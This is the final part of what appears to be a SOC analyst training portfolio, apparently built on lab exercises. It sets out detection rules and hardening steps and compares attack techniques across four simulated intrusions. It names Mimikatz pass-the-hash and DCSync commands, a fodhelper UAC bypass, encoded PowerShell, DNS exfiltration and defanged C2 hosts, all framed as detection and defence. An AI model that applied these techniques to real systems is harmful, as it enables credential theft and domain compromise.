| `fodhelper.exe` UAC Bypass          | Alert on `fodhelper.exe` spawning `powershell.exe` or `cmd.exe` (`process.parent.name: fodhelper.exe`).          |
| Encoded PowerShell & DNS Queries    | Correlate `powershell.exe` initiating external DNS queries (Sysmon EID 22) with `-EncodedCommand` / `FromBase64String`. |
| Mimikatz & Pass-the-Hash            | Alert on `sekurlsa::pth` or `lsadump::dcsync` in command-line telemetry, and monitor non-DC hosts issuing `DS-Replication-Get-Changes-All` (Event ID `4662`). |
| Lateral WinRM Execution             | Alert on `wsmprovhost.exe` spawning PowerShell or offensive binaries from workstation-to-workstation WinRM sessions. |
| Hardcoded Credentials in Shares     | Scan internal SMB shares (`ITFiles`) for plaintext credentials in `.ps1` scripts.                                 |

### Process & Architecture Improvements

1. **Block ISO/IMG Auto-Mounting:** Disable automatic mounting of `.iso` and `.img` files via Group Policy to neutralise Mark-of-the-Web (MoTW) bypasses.
2. **Enforce Tiered Administration & Disable NTLM where possible:** Prevent Domain Admin accounts (`administrator`, `backupda`) from logging onto workstations (`WKSTN-1327`) where their NTLM hashes can be harvested from LSASS; enable **Credential Guard** and **Protected Users** security group.
3. **Restrict PowerShell Remoting (WinRM):** Limit WinRM access strictly to dedicated Privileged Access Workstations (PAWs) via host-based firewalls.
4. **Application Allowlisting:** Deploy WDAC / AppLocker to block unauthorised executables (`mimikatz.exe`, `ransomboogey.exe`) in `C:\Windows\Temp\` and user profile directories.

---

## 11. Cross-Project TTP Comparison (Tempest vs. Storm 1–3)

Across all four investigations in this portfolio (**Tempest** and the three-stage **Storm** campaign targeting Quick Logistics LLC), the adversaries demonstrated a clear progression in evasion, tooling, lateral movement, and organisational impact.

### 11.1 Side-by-Side TTP Matrix

| Dimension              | 1. Tempest                                          | 2. Storm-1                                               | 3. Storm-2                                               | 4. Storm-3                                               |
|------------------------|-----------------------------------------------------|----------------------------------------------------------|----------------------------------------------------------|----------------------------------------------------------|
| **Investigation Focus**| Endpoint & Network Forensics (`.evtx`, `.pcapng`)   | Email, Endpoint JSON Logs & Network PCAP                 | Email, Macro Analysis & Memory Forensics (`.raw`)        | Enterprise SIEM Threat Hunting (**Elastic Stack**)       |
| **Target / Victim**    | Single workstation (`TEMPEST\benimaru`)             | Finance (`julianne.westcott@hotmail.com`)                | HR (`maxine.beck@quicklogisticcsorg...`)                 | CEO (`evan.hutchinson`) → Domain-wide (`quicklogistics.org`) |
| **Initial Access**     | Phishing download via Chrome (`free_magicules.doc`) | Spearphishing email via Elastic Email (`Invoice.zip` + password `Invoice_2023!`) | Spearphishing email pretending to be job applicant (`Resume_WesleyTaylor.doc`) | Compromised internal mailbox targeting CEO with ISO lure (`ProjectFinancialSummary_Q3.pdf`) |
| **Execution Vector**   | **CVE-2022-30190 (Follina)**: `WINWORD.exe` → `msdt.exe` → PowerShell | Password-protected ZIP → `.lnk` (`Invoice_20230103.lnk`) → UTF-16LE Base64 PowerShell | Malicious VBA Macro (`AutoOpen`) → `wscript.exe` executing `update.js` | ISO container (MoTW bypass) → HTML trigger → `xcopy.exe` + `rundll32.exe` (`review.dat,DllRegisterServer`) |
| **Defense Evasion**    | Base64 PowerShell; `certutil` LOLBIN; masqueraded service (`TempestUpdate2`) | Password-protected ZIP (sandbox bypass); fileless `iex`; UTF-8 byte-encoded POST; DNS tunnelling | Payload masqueraded as `update.png`; fileless Registry Base64 payload (`debug`) | ISO MoTW bypass; DLL disguised as `.dat`; `rundll32.exe`; `fodhelper.exe` UAC bypass; nested Base64+UTF-16LE |
| **C2 Infrastructure**  | HTTP (`phishteam[.]xyz`, `resolvecyber[.]xyz`), **Nim** binary (`first.exe`), **Chisel** SOCKS proxy | **Python** HTTP server (`cdn[.]bpakcaging[.]xyz:8080`) with `GET` polling / `POST` output + session header | HTTPS payload staging (`files[.]boogeymanisback[.]lol`) + C2 binary `updater.exe` (`128.199.95.189:8080`) | HTTP C2 (`cdn[.]bananapeelparty[.]net` / `165.232.170.151:80`) + external ransomware staging (`ff[.]sillytechninja[.]io`) |
| **Persistence**        | Startup Folder (`T1547.001`) + Windows Service `TempestUpdate2` (`T1543.003`) | None observed on disk (interactive in-memory C2 session)  | Scheduled Task `Updater` (Daily `09:00`) executing Registry-stored Base64 PowerShell | Scheduled Task `Review` (Daily `06:00`) invoking `rundll32.exe` + Registry persistence post-UAC bypass |
| **Privilege Escalation & Cred Access** | Harvested hardcoded password in `automation.ps1`; **PrintSpoofer** (`spf.exe`) abusing `SeImpersonatePrivilege` → `SYSTEM` | **Seatbelt** recon; `sq3.exe` reading Sticky Notes (`plum.sqlite`) for KeePass master key | Local HR workstation compromise (no domain escalation observed in RAM capture) | `fodhelper.exe` UAC bypass; **Mimikatz** LSASS dump + **PtH** (`itadmin`, `administrator`); `IT_Automation.ps1` creds; **DCSync** (`backupda`) |
| **Lateral Movement**   | Chisel reverse SOCKS proxy + local WinRM (`wsmprovhost.exe`) | None (single-host data theft)                            | None captured                                            | SMB share discovery (`WKSTN-1327`) + WinRM (`Invoke-Command` / `wsmprovhost.exe`) + PtH to Domain Controller & `WKSTN-0051` |
| **Final Impact**       | **Full single-host takeover**: SYSTEM shell, rogue local admin accounts (`shion`, `shuna`) | **Credential & financial data exfiltration**: KeePass vault (`protected_data.kdbx`) + credit card (`4024007128269551`) via **DNS tunnelling** | **HR workstation compromise**: persistent backdoor & active C2 access to sensitive HR documents | **Domain-wide AD compromise & imminent ransomware**: DCSync of DA accounts + `ransomboogey.exe` staged on `WKSTN-0051` |

### 11.2 Strategic Evolution of the Adversary

1. **Delivery & Evasion Sophistication (Document → Archive/LNK → Macro → ISO):**
   - **Tempest** relied on a public zero-click vulnerability (**CVE-2022-30190 / Follina**) via a `.doc` file.
   - **Storm-1** shifted to social engineering + **password-protected `.zip` + `.lnk`** to defeat automated email sandbox detonation.
   - **Storm-2** pivoted to **VBA macros** disguised via `.png` staging and stored its persistence payload entirely inside a **Registry key** (`HKCU\...\debug`).
   - **Storm-3** bypassed external email gateways altogether by abusing a previously compromised internal mailbox to target the **CEO** with an **ISO container** (evading Mark-of-the-Web) and DLL proxying (`rundll32.exe` + `.dat`).
2. **Persistence & Living-off-the-Land (LoL):**
   - Across all incidents, the attackers heavily abused legitimate Windows utilities (`certutil`, `nslookup`, `xcopy`, `rundll32`, `fodhelper`, `schtasks`, `sc.exe`, `powershell`). While **Tempest** created noisy artifacts (new local users + service), **Storm-2** and **Storm-3** blended into scheduled tasks (`Updater`, `Review`) and Registry-backed fileless execution.
3. **Escalating Organisational Impact (Single Host → Data Theft → Enterprise Ransomware):**
   - **Tempest** & **Storm-2** stopped at single-workstation control/persistence; **Storm-1** monetised access by stealthily exfiltrating a KeePass database over DNS (`nslookup`); **Storm-3** weaponised insecure IT operational practices (hardcoded passwords in `IT_Automation.ps1`, cached Domain Admin NTLM hashes on `WKSTN-1327`) to achieve **full Active Directory takeover (DCSync)** and stage **ransomware (`ransomboogey.exe`)**.

---

*Report prepared as part of the **SOC Level 1 Incident Investigation Portfolio** | Storm 3*  
*All IOCs are defanged and sourced from a controlled virtual environment for educational purposes.*
